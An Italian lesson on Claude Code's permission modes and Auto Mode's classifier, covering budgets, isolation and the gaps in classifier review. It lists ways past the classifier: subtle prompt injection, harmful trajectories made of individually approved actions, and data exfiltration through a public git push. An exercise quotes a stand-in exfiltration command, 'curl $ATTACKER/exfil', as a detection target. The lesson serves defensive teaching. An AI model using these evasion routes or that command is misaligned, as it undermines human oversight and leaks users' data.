# Modalità di permesso per gli agent autonomi

> Una scala dei permessi — livelli graduati di autonomia, dalla revisione di ogni azione all'approvazione di tutto — è il modo in cui un harness governa ciò che un agent autonomo può fare senza chiedere. Claude Code, l'esempio svolto di questa lezione, espone sei modalità di questo tipo: «plan» chiede prima di ogni azione, «default» (etichettata «Manual» nell'interfaccia) chiede solo per quelle rischiose, «acceptEdits» approva automaticamente le scritture sui file ma conferma comunque l'esecuzione di comandi shell, e «bypassPermissions» approva tutto. Auto Mode — la modalità di permesso `auto` — sostituisce l'approvazione per azione con un modello classificatore separato che esamina ogni azione prima che venga eseguita e blocca tutto ciò che va oltre quanto richiesto. I budget di azioni sono imposti tramite `max_turns` e `max_budget_usd`. La disponibilità di `auto` dipende da piano, abilitazione dell'organizzazione, modello e provider, e Anthropic è esplicita sul fatto che il classificatore da solo non basta.

**Type:** Learn
**Languages:** Python (stdlib, two-stage classifier simulator), TypeScript
**Prerequisites:** Phase 15 · 01 (Long-horizon agents), Phase 15 · 09 (Coding-agent landscape)
**Time:** ~45 minutes

## Il problema

Un coding agent autonomo sulla tua macchina è una categoria di sicurezza a sé. La superficie di attacco è tutto ciò che l'agent può raggiungere: file system, rete, credenziali, appunti, qualsiasi scheda del browser, qualsiasi terminale aperto. Bruce Schneier e altri lo hanno segnalato pubblicamente: gli agent che usano il computer non sono un «aggiornamento di funzionalità» dei chatbot, sono un nuovo tipo di strumento con un nuovo tipo di profilo di rischio.

Il sistema di permessi di Claude Code è la risposta di Anthropic. Invece di un solo interruttore «autonomo / non autonomo», ci sono sei modalità lungo una scala di capacità: plan → default → acceptEdits → … → bypassPermissions. Ogni modalità è un diverso compromesso tra velocità e revisione per singola azione. Auto Mode (marzo 2026) aggiunge un modello classificatore separato che toglie l'approvazione dal percorso critico dell'utente: esamina ogni azione prima che venga eseguita e blocca tutto ciò che va oltre la richiesta.

La domanda ingegneristica: che cosa intercetta questo sistema, che cosa lascia passare, e quale modalità merita davvero un dato task?

## Il concetto

### Le sei modalità di permesso

| Modalità | Comportamento | Quando usarla |
|---|---|---|
| `plan` | L'agent propone un piano; l'utente approva l'intero piano; ogni azione viene esaminata prima dell'esecuzione | Task non familiare; codice vicino alla produzione; prima volta che usi l'agent su un repo |
| `default` | Etichettata «Manual» nell'interfaccia. L'agent esegue le azioni; chiede conferma all'utente per ogni azione «rischiosa» (esecuzione shell, operazioni distruttive, chiamate di rete) | La maggior parte delle sessioni di coding interattive |
| `acceptEdits` | Le scritture sui file sono approvate in automatico; l'esecuzione shell e le chiamate di rete chiedono ancora conferma | Passata di refactoring su molti file |
| `auto` | Un modello classificatore separato esamina ogni azione prima che venga eseguita; blocca tutto ciò che va oltre la richiesta | Esecuzioni non presidiate a lungo orizzonte in un workspace circoscritto |
| `dontAsk` | Non chiede mai; le azioni non pre-approvate dalle regole di permesso sono negate | Sandbox effimere, job di CI, script di ricerca |
| `bypassPermissions` | Approva tutto | Documentata come «solo dentro container effimeri che sei disposto a buttare» |

(I nomi qui sopra corrispondono alla documentazione pubblica di Claude Code; l'interfaccia etichetta `default` come «Manual».)

### Auto Mode in una pagina

Auto Mode (lanciata il 24 marzo 2026) è la prima modalità di permesso a delegare a un modello l'approvazione per singola azione. Struttura:

1. **Un modello classificatore separato.** Esamina ogni azione proposta prima che venga eseguita, giudicandola rispetto al task dichiarato e allo stato corrente della sessione, e blocca tutto ciò che va oltre quanto richiesto. Le azioni bloccate tornano all'utente.
2. **Disponibilità condizionata.** Se `auto` venga offerta o meno dipende da piano, abilitazione dell'organizzazione, modello e provider.

I controlli di budget affiancano il classificatore:

- `max_turns` — iterazioni totali in una sessione.
- `max_budget_usd` — tetto in dollari che interrompe la sessione.
- limiti sul numero di azioni per strumento (non più di N chiamate `WebFetch`, ecc.).

### Che cosa intercetta il sistema

- Prompt injection diretta negli input degli strumenti, quando l'istruzione iniettata corrisponde a una forma di azione nota come rischiosa.
- Cicli ripetitivi di strumenti: il classificatore può vedere che l'azione N+1 è quasi identica all'azione N, cinque volte di fila.
- Comandi shell chiaramente fuori ambito in una sessione altrimenti di sola modifica di file.

### Che cosa può lasciar passare il sistema

- **Prompt injection sottile** che modula il comportamento senza produrre una singola azione segnalata. La prompt injection indiretta non è una vulnerabilità completamente correggibile (responsabile della preparedness di OpenAI, 2025, sui browser agent — vedi lezione 11).
- **Comportamenti scorretti a livello semantico.** Ogni singola azione può sembrare sicura mentre la traiettoria composta è dannosa. Il classificatore giudica l'azione; non ricostruisce l'intento dell'utente.
- **Esfiltrazione attraverso canali legittimi.** Scrivere dati in un file tuo e poi fare `git push` su un repo pubblico è una sequenza di azioni consentite la cui composizione è il problema.

### Inquadramento come research preview

Anthropic ha rilasciato Auto Mode come research preview. La documentazione è esplicita: il classificatore è uno strato, non una soluzione; ci si aspetta che gli utenti combinino Auto Mode con budget, allowlist, workspace isolati e audit delle traiettorie (lezioni 12–16). L'inquadramento come preview riflette anche il divario documentato tra valutazione e deployment (lezione 1): un classificatore che supera le valutazioni offline può comportarsi diversamente in una sessione reale in cui il contesto dell'utente è ambiguo.

### Dove sta questa scala nel tuo workflow

- Task non familiare: parti da `plan`. Leggere il piano costa meno che annullare un'esecuzione sbagliata.
- Refactoring noto: `acceptEdits` ti risparmia molti clic di conferma.
- Esecuzione in background non presidiata: `auto` solo dentro un workspace di cui hai misurato il raggio d'azione (niente credenziali, niente mount di produzione, nessun egress che non hai scelto).
- Container effimeri: `dontAsk` / `bypassPermissions` è accettabile se e solo se il container e le sue credenziali sono usa e getta.

```figure
autonomy-oversight
```

## Usalo

`code/main.py` simula un classificatore di revisione delle azioni come pipeline a due stadi: è una semplificazione didattica; la vera modalità `auto` si appoggia a un modello classificatore separato, non a un contratto documentato a due stadi. Lo Stadio 1 è una regola economica a parole chiave sulle azioni proposte; lo Stadio 2 è un revisore più lento con più regole. Il driver alimenta una breve traiettoria sintetica (azioni sicure, un tentativo di prompt injection, un ciclo ripetitivo) e mostra dove il classificatore intercetta e dove no.

## Mettilo in produzione

`outputs/skill-permission-mode-picker.md` abbina la descrizione di un task alla modalità di permesso giusta, ai tetti di budget e all'isolamento richiesto.

## Esercizi

1. Esegui `code/main.py`. Quale tipo di azione sintetica non viene mai segnalato dallo Stadio 1 ma è sempre intercettato dallo Stadio 2? Quale non è intercettato da nessuno dei due?

2. Estendi le regole dello Stadio 1 per intercettare una specifica forma nota come dannosa (per esempio `curl $ATTACKER/exfil`). Misura il tasso di falsi positivi sul campione di azioni benigne.

3. Leggi la documentazione di Anthropic «How the agent loop works». Elenca ogni stato esterno che l'agent tocca per impostazione predefinita in modalità `default`. Quali dovresti controllare separatamente prima di eseguire `auto` senza presidio?

4. Progetta un budget per un'esecuzione non presidiata di 24 ore: `max_turns`, `max_budget_usd`, tetti per strumento, allowlist. Giustifica ogni numero.

5. Descrivi una traiettoria in cui ogni singola azione è approvata dal classificatore, ma il comportamento composto è disallineato. (La lezione 14 spiega come kill switch e canary token affrontano il problema.)

## Termini chiave

| Termine | Cosa si dice | Cosa significa davvero |
|---|---|---|
| Modalità di permesso | «Quanto può fare l'agent» | Una di sei politiche con nome che controllano l'approvazione per singola azione |
| Modalità plan | «Chiedi prima di tutto» | L'agent scrive un piano; l'utente approva prima dell'esecuzione |
| acceptEdits | «Lascialo scrivere file» | Le scritture sui file sono approvate in automatico; l'esecuzione shell chiede ancora conferma |
| auto | «Approvazioni automatiche» | Un modello classificatore separato esamina ogni azione; blocca ciò che va oltre la richiesta |
| bypassPermissions | «YOLO totale» | Approva tutto; pensata per container effimeri |
| Stadio 1 (simulatore) | «Controllo rapido a parole chiave» | Regola economica sulle azioni proposte in `code/main.py` |
| Stadio 2 (simulatore) | «Revisione approfondita» | Revisore più lento con più regole per le azioni segnalate in `code/main.py` |
| Research preview | «Non GA» | Inquadramento di Anthropic per funzionalità di cui si sta ancora mappando la modalità di fallimento |

## Letture consigliate

- [Anthropic — How the agent loop works](https://code.claude.com/docs/en/agent-sdk/agent-loop) — modalità di permesso, budget, formato delle azioni.
- [Anthropic — Claude Managed Agents overview](https://platform.claude.com/docs/en/managed-agents/overview) — modello di esecuzione del servizio gestito.
- [Anthropic — Claude Code product page](https://www.anthropic.com/product/claude-code) — superficie delle funzionalità e annuncio di Auto Mode.
- [Anthropic — Claude's Constitution (January 2026)](https://www.anthropic.com/news/claudes-constitution) — lo strato basato sul ragionamento che orienta i giudizi del classificatore.
- [Anthropic — Measuring agent autonomy in practice](https://www.anthropic.com/research/measuring-agent-autonomy) — prospettiva interna sulla progettazione dei permessi a lungo orizzonte.
